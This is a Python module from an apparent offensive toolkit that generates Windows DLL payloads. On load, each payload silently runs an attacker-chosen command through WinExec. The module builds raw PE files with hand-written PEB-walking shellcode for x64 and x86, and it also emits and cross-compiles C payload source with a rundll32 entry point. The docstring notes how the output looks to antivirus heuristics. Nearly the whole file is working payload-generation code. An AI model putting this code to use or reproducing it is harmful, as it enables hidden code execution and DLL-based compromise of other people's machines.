"""
winxploit.payload.templates.dll_template - Minimal PE DLL Generator
=====================================================================

Generates valid Windows DLLs that execute a command via ``DllMain``
on ``DLL_PROCESS_ATTACH``.  No cross-compiler required -- the PE is
constructed directly from bytes using :mod:`struct`.

Two approaches are provided:

1. **Raw PE construction** (``generate_dll_x64`` / ``generate_dll_x86``):
   Builds a ~4 KB minimal PE DLL from scratch.  The ``.text`` section
   contains a small shellcode stub that resolves ``WinExec`` from the
   Import Address Table and calls it with the embedded command string.

2. **C source generation** (``generate_dll_source`` / ``compile_dll``):
   Emits a C source file that can be compiled with MinGW.  This approach
   produces more realistic-looking binaries and supports richer payloads.

Detection surface:
    - Tiny DLLs with minimal imports are suspicious to AV heuristics.
    - ``WinExec`` in the IAT is a common indicator.
    - The raw PE approach produces non-standard section layouts.
    - The C source approach produces more realistic PE headers.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import shutil
import struct
import subprocess
import tempfile
from pathlib import Path
from typing import Sequence

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# DOS header magic
MZ_MAGIC = b"MZ"

# PE signature
PE_SIGNATURE = b"PE\x00\x00"

# Machine types
IMAGE_FILE_MACHINE_AMD64 = 0x8664
IMAGE_FILE_MACHINE_I386 = 0x014C

# DLL characteristics
IMAGE_FILE_DLL = 0x2000
IMAGE_FILE_EXECUTABLE_IMAGE = 0x0002
IMAGE_FILE_LARGE_ADDRESS_AWARE = 0x0020

# Optional header magic
PE32_MAGIC = 0x10B
PE32PLUS_MAGIC = 0x20B

# Section characteristics
IMAGE_SCN_CNT_CODE = 0x00000020
IMAGE_SCN_CNT_INITIALIZED_DATA = 0x00000040
IMAGE_SCN_MEM_EXECUTE = 0x20000000
IMAGE_SCN_MEM_READ = 0x40000000
IMAGE_SCN_MEM_WRITE = 0x80000000

# Subsystem
IMAGE_SUBSYSTEM_WINDOWS_GUI = 2

# DLL_PROCESS_ATTACH
DLL_PROCESS_ATTACH = 1

# Alignment
FILE_ALIGNMENT = 0x200
SECTION_ALIGNMENT = 0x1000

# SW_HIDE constant for WinExec
SW_HIDE = 0

# ---------------------------------------------------------------------------
# Utility helpers
# ---------------------------------------------------------------------------


def _align(value: int, alignment: int) -> int:
    """Round *value* up to the nearest multiple of *alignment*."""
    return (value + alignment - 1) & ~(alignment - 1)


def _pad_to(data: bytes, size: int) -> bytes:
    """Pad *data* with null bytes to reach *size*."""
    if len(data) >= size:
        return data
    return data + b"\x00" * (size - len(data))


# ---------------------------------------------------------------------------
# x64 DLL generation (raw PE)
# ---------------------------------------------------------------------------


def generate_dll_x64(command: str) -> bytes:
    """Generate a minimal x64 PE DLL that executes *command* via ``WinExec``.

    The generated DLL calls ``WinExec(command, SW_HIDE)`` when loaded
    (``DLL_PROCESS_ATTACH``).  The PE is constructed entirely from
    bytes -- no compiler is required.

    Args:
        command: The Windows command to execute when the DLL is loaded.

    Returns:
        Raw bytes of a valid x64 Windows DLL.
    """
    command_bytes = command.encode("ascii") + b"\x00"
    return _build_pe_dll(command_bytes, arch="x64")


def generate_dll_x86(command: str) -> bytes:
    """Generate a minimal x86 PE DLL that executes *command* via ``WinExec``.

    Same as :func:`generate_dll_x64` but targets 32-bit Windows.

    Args:
        command: The Windows command to execute when the DLL is loaded.

    Returns:
        Raw bytes of a valid x86 Windows DLL.
    """
    command_bytes = command.encode("ascii") + b"\x00"
    return _build_pe_dll(command_bytes, arch="x86")


# ---------------------------------------------------------------------------
# Internal PE construction
# ---------------------------------------------------------------------------


def _build_pe_dll(command_bytes: bytes, arch: str = "x64") -> bytes:
    """Build a complete minimal PE DLL from scratch.

    The PE has two sections:
    - ``.text``:  DllMain shellcode that calls WinExec.
    - ``.rdata``: Import directory for kernel32.dll!WinExec.

    Args:
        command_bytes: Null-terminated ASCII command string.
        arch: Target architecture (``"x64"`` or ``"x86"``).

    Returns:
        Complete PE DLL as bytes.
    """
    is_64 = arch == "x64"

    # -- Build import table --------------------------------------------------
    # We need: kernel32.dll -> WinExec
    import_data = _build_import_table(b"kernel32.dll", [b"WinExec"], is_64)

    # -- Build shellcode (DllMain body) --------------------------------------
    shellcode = _build_dllmain_shellcode(command_bytes, is_64)

    # -- Calculate sizes and offsets -----------------------------------------
    dos_header_size = 64  # Standard DOS header
    pe_sig_size = 4
    coff_header_size = 20
    optional_header_size = 240 if is_64 else 224
    num_sections = 2
    section_header_size = 40 * num_sections
    headers_size = _align(
        dos_header_size + pe_sig_size + coff_header_size
        + optional_header_size + section_header_size,
        FILE_ALIGNMENT,
    )

    # .text section
    text_raw_size = _align(len(shellcode), FILE_ALIGNMENT)
    text_rva = SECTION_ALIGNMENT
    text_file_offset = headers_size

    # .rdata section (imports)
    rdata_raw_size = _align(len(import_data), FILE_ALIGNMENT)
    rdata_rva = _align(text_rva + len(shellcode), SECTION_ALIGNMENT)
    rdata_file_offset = text_file_offset + text_raw_size

    image_size = _align(rdata_rva + rdata_raw_size, SECTION_ALIGNMENT)

    # -- DOS Header ----------------------------------------------------------
    dos_header = bytearray(64)
    dos_header[0:2] = MZ_MAGIC
    # e_lfanew: offset to PE signature
    struct.pack_into("<I", dos_header, 60, 64)

    # -- COFF Header ---------------------------------------------------------
    machine = IMAGE_FILE_MACHINE_AMD64 if is_64 else IMAGE_FILE_MACHINE_I386
    characteristics = (
        IMAGE_FILE_EXECUTABLE_IMAGE | IMAGE_FILE_DLL | IMAGE_FILE_LARGE_ADDRESS_AWARE
    )
    coff_header = struct.pack(
        "<HHIIIHH",
        machine,              # Machine
        num_sections,         # NumberOfSections
        0,                    # TimeDateStamp
        0,                    # PointerToSymbolTable
        0,                    # NumberOfSymbols
        optional_header_size, # SizeOfOptionalHeader
        characteristics,      # Characteristics
    )

    # -- Optional Header -----------------------------------------------------
    if is_64:
        optional_header = _build_optional_header_64(
            text_rva=text_rva,
            headers_size=headers_size,
            image_size=image_size,
            import_dir_rva=rdata_rva,
            import_dir_size=len(import_data),
        )
    else:
        optional_header = _build_optional_header_32(
            text_rva=text_rva,
            headers_size=headers_size,
            image_size=image_size,
            import_dir_rva=rdata_rva,
            import_dir_size=len(import_data),
        )

    # -- Section Headers -----------------------------------------------------
    text_section = _build_section_header(
        name=b".text\x00\x00\x00",
        virtual_size=len(shellcode),
        virtual_address=text_rva,
        raw_size=text_raw_size,
        raw_offset=text_file_offset,
        characteristics=(
            IMAGE_SCN_CNT_CODE | IMAGE_SCN_MEM_EXECUTE | IMAGE_SCN_MEM_READ
        ),
    )

    rdata_section = _build_section_header(
        name=b".rdata\x00\x00",
        virtual_size=len(import_data),
        virtual_address=rdata_rva,
        raw_size=rdata_raw_size,
        raw_offset=rdata_file_offset,
        characteristics=IMAGE_SCN_CNT_INITIALIZED_DATA | IMAGE_SCN_MEM_READ,
    )

    # -- Assemble the PE -----------------------------------------------------
    pe = bytearray()
    pe += dos_header
    pe += PE_SIGNATURE
    pe += coff_header
    pe += optional_header

    pe += text_section
    pe += rdata_section

    # Pad headers to alignment
    pe = bytearray(_pad_to(bytes(pe), headers_size))

    # .text section data
    pe += _pad_to(shellcode, text_raw_size)

    # .rdata section data
    pe += _pad_to(import_data, rdata_raw_size)

    return bytes(pe)


def _build_optional_header_64(
    *,
    text_rva: int,
    headers_size: int,
    image_size: int,
    import_dir_rva: int,
    import_dir_size: int,
) -> bytes:
    """Build a PE32+ (x64) Optional Header."""
    # Number of data directory entries
    num_data_dirs = 16

    oh = bytearray()

    # Standard fields
    oh += struct.pack("<H", PE32PLUS_MAGIC)      # Magic
    oh += struct.pack("<BB", 14, 0)               # LinkerVersion
    oh += struct.pack("<I", SECTION_ALIGNMENT)    # SizeOfCode
    oh += struct.pack("<I", SECTION_ALIGNMENT)    # SizeOfInitializedData
    oh += struct.pack("<I", 0)                    # SizeOfUninitializedData
    oh += struct.pack("<I", text_rva)             # AddressOfEntryPoint
    oh += struct.pack("<I", text_rva)             # BaseOfCode

    # PE32+ specific fields
    oh += struct.pack("<Q", 0x180000000)          # ImageBase
    oh += struct.pack("<I", SECTION_ALIGNMENT)    # SectionAlignment
    oh += struct.pack("<I", FILE_ALIGNMENT)       # FileAlignment
    oh += struct.pack("<HH", 6, 0)               # OS Version
    oh += struct.pack("<HH", 0, 0)               # Image Version
    oh += struct.pack("<HH", 6, 0)               # Subsystem Version
    oh += struct.pack("<I", 0)                    # Win32VersionValue
    oh += struct.pack("<I", image_size)           # SizeOfImage
    oh += struct.pack("<I", headers_size)         # SizeOfHeaders
    oh += struct.pack("<I", 0)                    # CheckSum
    oh += struct.pack("<H", IMAGE_SUBSYSTEM_WINDOWS_GUI)  # Subsystem
    oh += struct.pack("<H", 0x0160)               # DllCharacteristics (DYNAMIC_BASE|NX_COMPAT|NO_SEH)
    oh += struct.pack("<Q", 0x100000)             # SizeOfStackReserve
    oh += struct.pack("<Q", 0x1000)               # SizeOfStackCommit
    oh += struct.pack("<Q", 0x100000)             # SizeOfHeapReserve
    oh += struct.pack("<Q", 0x1000)               # SizeOfHeapCommit
    oh += struct.pack("<I", 0)                    # LoaderFlags
    oh += struct.pack("<I", num_data_dirs)        # NumberOfRvaAndSizes

    # Data directories (16 entries, each 8 bytes)
    for i in range(num_data_dirs):
        if i == 1:
            # Import Directory
            oh += struct.pack("<II", import_dir_rva, import_dir_size)
        else:
            oh += struct.pack("<II", 0, 0)

    return bytes(oh)


def _build_optional_header_32(
    *,
    text_rva: int,
    headers_size: int,
    image_size: int,
    import_dir_rva: int,
    import_dir_size: int,
) -> bytes:
    """Build a PE32 (x86) Optional Header."""
    num_data_dirs = 16

    oh = bytearray()

    # Standard fields
    oh += struct.pack("<H", PE32_MAGIC)           # Magic
    oh += struct.pack("<BB", 14, 0)               # LinkerVersion
    oh += struct.pack("<I", SECTION_ALIGNMENT)    # SizeOfCode
    oh += struct.pack("<I", SECTION_ALIGNMENT)    # SizeOfInitializedData
    oh += struct.pack("<I", 0)                    # SizeOfUninitializedData
    oh += struct.pack("<I", text_rva)             # AddressOfEntryPoint
    oh += struct.pack("<I", text_rva)             # BaseOfCode
    oh += struct.pack("<I", text_rva)             # BaseOfData (PE32 only)

    # PE32 specific fields
    oh += struct.pack("<I", 0x10000000)           # ImageBase
    oh += struct.pack("<I", SECTION_ALIGNMENT)    # SectionAlignment
    oh += struct.pack("<I", FILE_ALIGNMENT)       # FileAlignment
    oh += struct.pack("<HH", 6, 0)               # OS Version
    oh += struct.pack("<HH", 0, 0)               # Image Version
    oh += struct.pack("<HH", 6, 0)               # Subsystem Version
    oh += struct.pack("<I", 0)                    # Win32VersionValue
    oh += struct.pack("<I", image_size)           # SizeOfImage
    oh += struct.pack("<I", headers_size)         # SizeOfHeaders
    oh += struct.pack("<I", 0)                    # CheckSum
    oh += struct.pack("<H", IMAGE_SUBSYSTEM_WINDOWS_GUI)  # Subsystem
    oh += struct.pack("<H", 0x0160)               # DllCharacteristics
    oh += struct.pack("<I", 0x100000)             # SizeOfStackReserve
    oh += struct.pack("<I", 0x1000)               # SizeOfStackCommit
    oh += struct.pack("<I", 0x100000)             # SizeOfHeapReserve
    oh += struct.pack("<I", 0x1000)               # SizeOfHeapCommit
    oh += struct.pack("<I", 0)                    # LoaderFlags
    oh += struct.pack("<I", num_data_dirs)        # NumberOfRvaAndSizes

    # Data directories
    for i in range(num_data_dirs):
        if i == 1:
            oh += struct.pack("<II", import_dir_rva, import_dir_size)
        else:
            oh += struct.pack("<II", 0, 0)

    return bytes(oh)


def _build_section_header(
    *,
    name: bytes,
    virtual_size: int,
    virtual_address: int,
    raw_size: int,
    raw_offset: int,
    characteristics: int,
) -> bytes:
    """Build a single 40-byte IMAGE_SECTION_HEADER."""
    return struct.pack(
        "<8sIIIIIIHHI",
        name[:8],           # Name (8 bytes)
        virtual_size,       # VirtualSize
        virtual_address,    # VirtualAddress
        raw_size,           # SizeOfRawData
        raw_offset,         # PointerToRawData
        0,                  # PointerToRelocations
        0,                  # PointerToLinenumbers
        0,                  # NumberOfRelocations
        0,                  # NumberOfLinenumbers
        characteristics,    # Characteristics
    )


def _build_import_table(
    dll_name: bytes,
    func_names: Sequence[bytes],
    is_64: bool,
) -> bytes:
    """Build a minimal import directory for one DLL with given functions.

    The import directory is laid out as:

    1. Import Directory Table (one entry + null terminator)
    2. Import Lookup Table (ILT)
    3. Import Address Table (IAT) -- mirrors ILT
    4. Hint/Name entries for each function
    5. DLL name string

    Args:
        dll_name:   Null-terminated DLL name (e.g. ``b"kernel32.dll"``).
        func_names: List of function names to import.
        is_64:      Whether to produce 64-bit thunks (8 bytes each).

    Returns:
        The complete import section data as bytes.
    """
    ptr_size = 8 if is_64 else 4

    # Calculate sizes
    idt_size = 20 * 2  # One entry + null terminator (20 bytes each)
    num_funcs = len(func_names)
    thunk_size = ptr_size * (num_funcs + 1)  # +1 for null terminator

    # We lay out: IDT | ILT | IAT | Hint/Name entries | DLL name
    ilt_offset = idt_size
    iat_offset = ilt_offset + thunk_size
    hint_name_offset = iat_offset + thunk_size

    # Build Hint/Name entries
    hint_names = bytearray()
    hint_name_rvas: list[int] = []
    for func_name in func_names:
        hint_name_rvas.append(hint_name_offset + len(hint_names))
        # Hint (2 bytes) + Name (null-terminated) + padding
        entry = struct.pack("<H", 0) + func_name + b"\x00"
        if len(entry) % 2 != 0:
            entry += b"\x00"
        hint_names += entry

    dll_name_offset = hint_name_offset + len(hint_names)
    dll_name_data = dll_name + b"\x00"

    # Build ILT entries (point to Hint/Name entries)
    ilt = bytearray()
    for rva in hint_name_rvas:
        if is_64:
            ilt += struct.pack("<Q", rva)
        else:
            ilt += struct.pack("<I", rva)
    # Null terminator
    ilt += b"\x00" * ptr_size

    # IAT is identical to ILT before binding
    iat = bytes(ilt)

    # Build Import Directory Table entry
    idt = struct.pack(
        "<IIIII",
        ilt_offset,       # OriginalFirstThunk (ILT RVA, relative within section)
        0,                # TimeDateStamp
        0,                # ForwarderChain
        dll_name_offset,  # Name RVA (relative within section)
        iat_offset,       # FirstThunk (IAT RVA, relative within section)
    )
    # Null terminator entry
    idt += b"\x00" * 20

    # Assemble the complete import data
    result = bytearray()
    result += idt
    result += ilt
    result += iat
    result += hint_names
    result += dll_name_data

    return bytes(result)


def _build_dllmain_shellcode(command_bytes: bytes, is_64: bool) -> bytes:
    """Build DllMain shellcode that calls WinExec(command, SW_HIDE).

    The shellcode performs the following:
    1. Check if ``fdwReason == DLL_PROCESS_ATTACH`` (1).
    2. If so, call ``WinExec(command_string, 0)``.
    3. Return TRUE (1).

    The WinExec address is resolved via the IAT at load time.

    Args:
        command_bytes: Null-terminated ASCII command string.
        is_64: Whether to generate x64 (True) or x86 (False) code.

    Returns:
        Shellcode bytes with the command string appended.
    """
    if is_64:
        return _build_dllmain_x64(command_bytes)
    else:
        return _build_dllmain_x86(command_bytes)


def _build_dllmain_x64(command_bytes: bytes) -> bytes:
    """Build x64 DllMain shellcode.

    Register conventions (Microsoft x64 calling convention):
        - rcx = hinstDLL
        - rdx = fdwReason
        - r8  = lpvReserved

    The shellcode:
        1. Compare rdx to DLL_PROCESS_ATTACH (1)
        2. If not, jump to return TRUE
        3. Load command string address (RIP-relative)
        4. Call WinExec(command, SW_HIDE=0)
        5. Return TRUE (1)
    """
    # Calculate offset to command string from end of code
    code = bytearray()

    # push rbp
    code += b"\x55"
    # mov rbp, rsp
    code += b"\x48\x89\xe5"
    # sub rsp, 0x30 (shadow space + alignment)
    code += b"\x48\x83\xec\x30"

    # cmp edx, 1 (DLL_PROCESS_ATTACH)
    code += b"\x83\xfa\x01"
    # jne return_true (skip WinExec call)
    jne_offset_pos = len(code)
    code += b"\x75\x00"  # Placeholder for offset

    # lea rcx, [rip + offset_to_command]
    # (will be filled in after we know the code length)
    lea_pos = len(code)
    code += b"\x48\x8d\x0d"
    code += b"\x00\x00\x00\x00"  # 32-bit RIP-relative offset placeholder

    # xor edx, edx (SW_HIDE = 0)
    code += b"\x31\xd2"

    # mov rax, WinExec address -- we use a simple call to a fixed thunk
    # Instead, use a direct call pattern: call [rip+0] style
    # For simplicity, we use a direct syscall-like approach:
    # Actually, we embed a simple sub rsp, call approach
    # The IAT-based approach requires knowing the IAT RVA, which is
    # complex for a minimal stub.  Instead, we use LoadLibrary+GetProcAddress
    # pattern, or more practically, we make a shellcode that uses
    # PEB walking to find kernel32!WinExec.

    # PEB-walking shellcode for x64 to find WinExec:
    # This is a well-known technique: walk PEB -> LDR -> InMemoryOrderModuleList
    # to find kernel32.dll, then walk its export table for WinExec.
    #
    # For maintainability, we store the full PEB-walk stub here.

    # Reset code -- we use the full PEB walk approach instead
    code = bytearray()

    # DllMain(hinstDLL, fdwReason, lpvReserved)
    # rcx = hinstDLL, rdx = fdwReason, r8 = lpvReserved
    #
    # Full x64 DllMain with PEB walk:

    # Function prologue
    code += b"\x55"                    # push rbp
    code += b"\x48\x89\xe5"           # mov rbp, rsp
    code += b"\x48\x83\xec\x60"      # sub rsp, 0x60

    # Check fdwReason == DLL_PROCESS_ATTACH
    code += b"\x83\xfa\x01"           # cmp edx, 1
    jne_pos = len(code)
    code += b"\x0f\x85\x00\x00\x00\x00"  # jne return_true (32-bit offset placeholder)

    # --- PEB walk to find kernel32 base ---
    # mov rax, gs:[0x60]  -- PEB
    code += b"\x65\x48\x8b\x04\x25\x60\x00\x00\x00"
    # mov rax, [rax+0x18]  -- PEB->Ldr
    code += b"\x48\x8b\x40\x18"
    # mov rax, [rax+0x20]  -- Ldr->InMemoryOrderModuleList.Flink
    code += b"\x48\x8b\x40\x20"
    # mov rax, [rax]       -- second entry (ntdll.dll)
    code += b"\x48\x8b\x00"
    # mov rax, [rax]       -- third entry (kernel32.dll)
    code += b"\x48\x8b\x00"
    # mov rbx, [rax+0x20]  -- DllBase (kernel32 base address)
    code += b"\x48\x8b\x58\x20"

    # --- Walk kernel32 export table for WinExec ---
    # mov eax, [rbx+0x3c]   -- e_lfanew
    code += b"\x8b\x43\x3c"
    # lea r8, [rbx+rax]     -- PE header
    code += b"\x4c\x8d\x04\x03"
    # mov eax, [r8+0x88]    -- Export Directory RVA (offset 0x88 in PE64)
    code += b"\x41\x8b\x80\x88\x00\x00\x00"
    # lea r8, [rbx+rax]     -- Export Directory
    code += b"\x4c\x8d\x04\x03"

    # mov ecx, [r8+0x18]    -- NumberOfNames
    code += b"\x41\x8b\x48\x18"
    # mov eax, [r8+0x20]    -- AddressOfNames RVA
    code += b"\x41\x8b\x40\x20"
    # lea rdx, [rbx+rax]    -- AddressOfNames
    code += b"\x48\x8d\x14\x03"

    # Search loop for "WinExec"
    # r9 = counter (starts at ecx-1, counts down)
    code += b"\x41\x89\xc9"           # mov r9d, ecx
    code += b"\x41\xff\xc9"           # dec r9d

    search_loop = len(code)
    # mov eax, [rdx+r9*4]   -- name RVA
    code += b"\x42\x8b\x04\x8a"
    # lea rsi, [rbx+rax]    -- name string
    code += b"\x48\x8d\x34\x03"

    # Compare first 7 bytes against "WinExec"
    # cmp dword [rsi], 'WinE' (0x456E6957)
    code += b"\x81\x3e\x57\x69\x6e\x45"
    jne_search = len(code)
    code += b"\x75\x0a"               # jne next_name
    # cmp word [rsi+4], 'xe' (0x6578)
    code += b"\x66\x81\x7e\x04\x78\x65"
    jne_search2 = len(code)
    code += b"\x75\x02"               # jne next_name
    # jmp found
    jmp_found = len(code)
    code += b"\xeb\x00"               # jmp found (placeholder)

    # next_name:
    next_name_pos = len(code)
    code += b"\x41\xff\xc9"           # dec r9d
    code += b"\x79"                   # jns search_loop
    jns_offset = len(code)
    code += bytes([((search_loop - (len(code) + 1)) & 0xFF)])

    # Fall through if not found -> return TRUE
    jmp_ret_pos = len(code)
    code += b"\xeb\x00"               # jmp return_true (placeholder)

    # found:
    found_pos = len(code)

    # Fix up the jmp found offset
    code[jmp_found + 1] = (found_pos - (jmp_found + 2)) & 0xFF

    # Fix up jne next_name offsets
    code[jne_search + 1] = (next_name_pos - (jne_search + 2)) & 0xFF
    code[jne_search2 + 1] = (next_name_pos - (jne_search2 + 2)) & 0xFF

    # Resolve function address from ordinal table
    # mov eax, [r8+0x24]    -- AddressOfNameOrdinals RVA
    code += b"\x41\x8b\x40\x24"
    # lea rcx, [rbx+rax]    -- AddressOfNameOrdinals
    code += b"\x48\x8d\x0c\x03"
    # movzx eax, word [rcx+r9*2]  -- ordinal
    code += b"\x42\x0f\xb7\x04\x49"
    # mov ecx, [r8+0x1c]    -- AddressOfFunctions RVA
    code += b"\x41\x8b\x48\x1c"
    # lea rcx, [rbx+rcx]    -- AddressOfFunctions
    code += b"\x48\x8d\x0c\x0b"
    # mov eax, [rcx+rax*4]  -- function RVA
    code += b"\x8b\x04\x81"
    # lea rax, [rbx+rax]    -- function address (WinExec)
    code += b"\x48\x8d\x04\x03"
    # Save WinExec address
    code += b"\x49\x89\xc2"           # mov r10, rax

    # Call WinExec(command, SW_HIDE)
    # lea rcx, [rip + command_offset]
    cmd_lea_pos = len(code)
    code += b"\x48\x8d\x0d"
    code += b"\x00\x00\x00\x00"       # 32-bit RIP-relative offset placeholder

    # xor edx, edx  (SW_HIDE = 0)
    code += b"\x31\xd2"

    # sub rsp, 0x20 (shadow space for call)
    code += b"\x48\x83\xec\x20"

    # call r10
    code += b"\x41\xff\xd2"

    # add rsp, 0x20
    code += b"\x48\x83\xc4\x20"

    # return_true:
    return_true_pos = len(code)

    # Fix up jne to return_true
    offset_32 = return_true_pos - (jne_pos + 6)
    struct.pack_into("<i", code, jne_pos + 2, offset_32)

    # Fix up jmp return_true from search failure
    code[jmp_ret_pos + 1] = (return_true_pos - (jmp_ret_pos + 2)) & 0xFF

    # mov eax, 1  (return TRUE)
    code += b"\xb8\x01\x00\x00\x00"

    # leave
    code += b"\xc9"
    # ret
    code += b"\xc3"

    # Command string follows the code
    cmd_offset = len(code) - (cmd_lea_pos + 7)  # RIP-relative from after LEA instruction
    struct.pack_into("<i", code, cmd_lea_pos + 3, cmd_offset)

    code += command_bytes

    return bytes(code)


def _build_dllmain_x86(command_bytes: bytes) -> bytes:
    """Build x86 DllMain shellcode that PEB-walks to find WinExec.

    Uses the stdcall convention:
        DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved)
        Stack: [ret][hinstDLL][fdwReason][lpvReserved]
    """
    code = bytearray()

    # Function prologue
    code += b"\x55"                    # push ebp
    code += b"\x89\xe5"               # mov ebp, esp
    code += b"\x83\xec\x40"          # sub esp, 0x40

    # cmp dword [ebp+0xc], 1  (fdwReason == DLL_PROCESS_ATTACH)
    code += b"\x83\x7d\x0c\x01"
    jne_pos = len(code)
    code += b"\x0f\x85\x00\x00\x00\x00"  # jne return_true (placeholder)

    # --- PEB walk for x86 ---
    # mov eax, fs:[0x30]  -- PEB
    code += b"\x64\xa1\x30\x00\x00\x00"
    # mov eax, [eax+0x0c]  -- PEB->Ldr
    code += b"\x8b\x40\x0c"
    # mov eax, [eax+0x14]  -- Ldr->InMemoryOrderModuleList.Flink
    code += b"\x8b\x40\x14"
    # mov eax, [eax]       -- second entry (ntdll)
    code += b"\x8b\x00"
    # mov eax, [eax]       -- third entry (kernel32)
    code += b"\x8b\x00"
    # mov ebx, [eax+0x10]  -- DllBase
    code += b"\x8b\x58\x10"

    # --- Walk kernel32 export table ---
    # mov eax, [ebx+0x3c]   -- e_lfanew
    code += b"\x8b\x43\x3c"
    # lea edi, [ebx+eax]    -- PE header
    code += b"\x8d\x3c\x03"
    # mov eax, [edi+0x78]   -- Export Directory RVA (offset 0x78 in PE32)
    code += b"\x8b\x47\x78"
    # lea edi, [ebx+eax]    -- Export Directory
    code += b"\x8d\x3c\x03"

    # mov ecx, [edi+0x18]   -- NumberOfNames
    code += b"\x8b\x4f\x18"
    # mov eax, [edi+0x20]   -- AddressOfNames RVA
    code += b"\x8b\x47\x20"
    # lea edx, [ebx+eax]    -- AddressOfNames
    code += b"\x8d\x14\x03"

    # Search loop: esi = counter
    code += b"\x89\xce"               # mov esi, ecx
    code += b"\x4e"                   # dec esi

    search_loop = len(code)
    # mov eax, [edx+esi*4]
    code += b"\x8b\x04\xb2"
    # lea eax, [ebx+eax]     -- name string
    code += b"\x8d\x04\x03"

    # cmp dword [eax], 'WinE'
    code += b"\x81\x38\x57\x69\x6e\x45"
    jne_next = len(code)
    code += b"\x75\x08"               # jne next
    # cmp word [eax+4], 'xe'
    code += b"\x66\x81\x78\x04\x78\x65"
    jne_next2 = len(code)
    code += b"\x75\x00"               # jne next (placeholder)

    # jmp found
    jmp_found = len(code)
    code += b"\xeb\x00"               # placeholder

    next_pos = len(code)
    code[jne_next2 + 1] = (next_pos - (jne_next2 + 2)) & 0xFF
    code[jne_next + 1] = (next_pos - (jne_next + 2)) & 0xFF

    code += b"\x4e"                   # dec esi
    code += b"\x79"                   # jns search_loop
    jns_off = len(code)
    code += bytes([((search_loop - (len(code) + 1)) & 0xFF)])

    # Not found -> jump to return
    jmp_ret = len(code)
    code += b"\xeb\x00"               # placeholder

    found_pos = len(code)
    code[jmp_found + 1] = (found_pos - (jmp_found + 2)) & 0xFF

    # Resolve: ordinals table
    # mov eax, [edi+0x24]
    code += b"\x8b\x47\x24"
    # lea ecx, [ebx+eax]
    code += b"\x8d\x0c\x03"
    # movzx eax, word [ecx+esi*2]
    code += b"\x0f\xb7\x04\x71"
    # mov ecx, [edi+0x1c]
    code += b"\x8b\x4f\x1c"
    # lea ecx, [ebx+ecx]
    code += b"\x8d\x0c\x0b"
    # mov eax, [ecx+eax*4]
    code += b"\x8b\x04\x81"
    # lea eax, [ebx+eax]    -- WinExec address
    code += b"\x8d\x04\x03"

    # Call WinExec(command, SW_HIDE)
    # push 0 (SW_HIDE)
    code += b"\x6a\x00"

    # call/push command string address
    call_pos = len(code)
    code += b"\xe8\x00\x00\x00\x00"  # call $+5 (get EIP)
    delta_pos = len(code)
    code += b"\x59"                   # pop ecx (ecx = current EIP)
    # We need to add offset from here to command string
    add_ecx_pos = len(code)
    code += b"\x81\xc1\x00\x00\x00\x00"  # add ecx, offset_to_cmd (placeholder)
    code += b"\x51"                   # push ecx (command string pointer)

    # call eax (WinExec)
    code += b"\xff\xd0"

    # return_true:
    return_true_pos = len(code)

    # Fix up jne
    offset_32 = return_true_pos - (jne_pos + 6)
    struct.pack_into("<i", code, jne_pos + 2, offset_32)
    code[jmp_ret + 1] = (return_true_pos - (jmp_ret + 2)) & 0xFF

    # mov eax, 1
    code += b"\xb8\x01\x00\x00\x00"
    # leave
    code += b"\xc9"
    # ret 0xc  (stdcall, 3 args)
    code += b"\xc2\x0c\x00"

    # Command string offset from delta_pos
    cmd_string_pos = len(code)
    cmd_offset = cmd_string_pos - delta_pos
    struct.pack_into("<I", code, add_ecx_pos + 2, cmd_offset)

    code += command_bytes

    return bytes(code)


# ---------------------------------------------------------------------------
# C source generation approach (MinGW)
# ---------------------------------------------------------------------------


def generate_dll_source(command: str) -> str:
    """Generate C source code for a DLL that executes *command* on load.

    The generated source can be compiled with MinGW::

        x86_64-w64-mingw32-gcc -shared -o payload.dll payload.c
        i686-w64-mingw32-gcc -shared -o payload.dll payload.c

    Args:
        command: The command to execute when the DLL is loaded.

    Returns:
        C source code as a string.
    """
    escaped_cmd = command.replace("\\", "\\\\").replace('"', '\\"')
    return f"""\
/*
 * Winxploit DLL payload
 * Executes a command via WinExec on DLL_PROCESS_ATTACH.
 *
 * Compile (x64):
 *   x86_64-w64-mingw32-gcc -shared -o payload.dll payload.c
 *
 * Compile (x86):
 *   i686-w64-mingw32-gcc -shared -o payload.dll payload.c
 */

#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved)
{{
    switch (dwReason)
    {{
    case DLL_PROCESS_ATTACH:
        WinExec("{escaped_cmd}", SW_HIDE);
        break;
    case DLL_PROCESS_DETACH:
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
        break;
    }}
    return TRUE;
}}

/* Export a dummy function so the DLL can be loaded with rundll32 */
__declspec(dllexport) void CALLBACK Run(HWND hwnd, HINSTANCE hinst,
                                         LPSTR lpszCmdLine, int nCmdShow)
{{
    WinExec("{escaped_cmd}", SW_HIDE);
}}
"""


def compile_dll(
    source: str,
    output: Path,
    arch: str = "x64",
) -> Path | None:
    """Compile C source into a Windows DLL using MinGW.

    Requires ``x86_64-w64-mingw32-gcc`` (for x64) or
    ``i686-w64-mingw32-gcc`` (for x86) to be installed and on ``$PATH``.

    Args:
        source: C source code string.
        output: Path where the compiled DLL will be written.
        arch:   Target architecture (``"x64"`` or ``"x86"``).

    Returns:
        The *output* path on success, or ``None`` if the compiler is
        not available or compilation fails.
    """
    compiler = (
        "x86_64-w64-mingw32-gcc" if arch == "x64"
        else "i686-w64-mingw32-gcc"
    )

    if shutil.which(compiler) is None:
        logger.warning(
            "Cross-compiler '%s' not found on PATH; cannot compile DLL",
            compiler,
        )
        return None

    with tempfile.NamedTemporaryFile(
        mode="w", suffix=".c", delete=False
    ) as src_file:
        src_file.write(source)
        src_path = Path(src_file.name)

    try:
        result = subprocess.run(
            [compiler, "-shared", "-o", str(output), str(src_path)],
            capture_output=True,
            text=True,
            timeout=30,
        )
        if result.returncode != 0:
            logger.error("DLL compilation failed: %s", result.stderr)
            return None
        logger.info("DLL compiled successfully: %s", output)
        return output
    except subprocess.TimeoutExpired:
        logger.error("DLL compilation timed out")
        return None
    except OSError as exc:
        logger.error("DLL compilation error: %s", exc)
        return None
    finally:
        src_path.unlink(missing_ok=True)
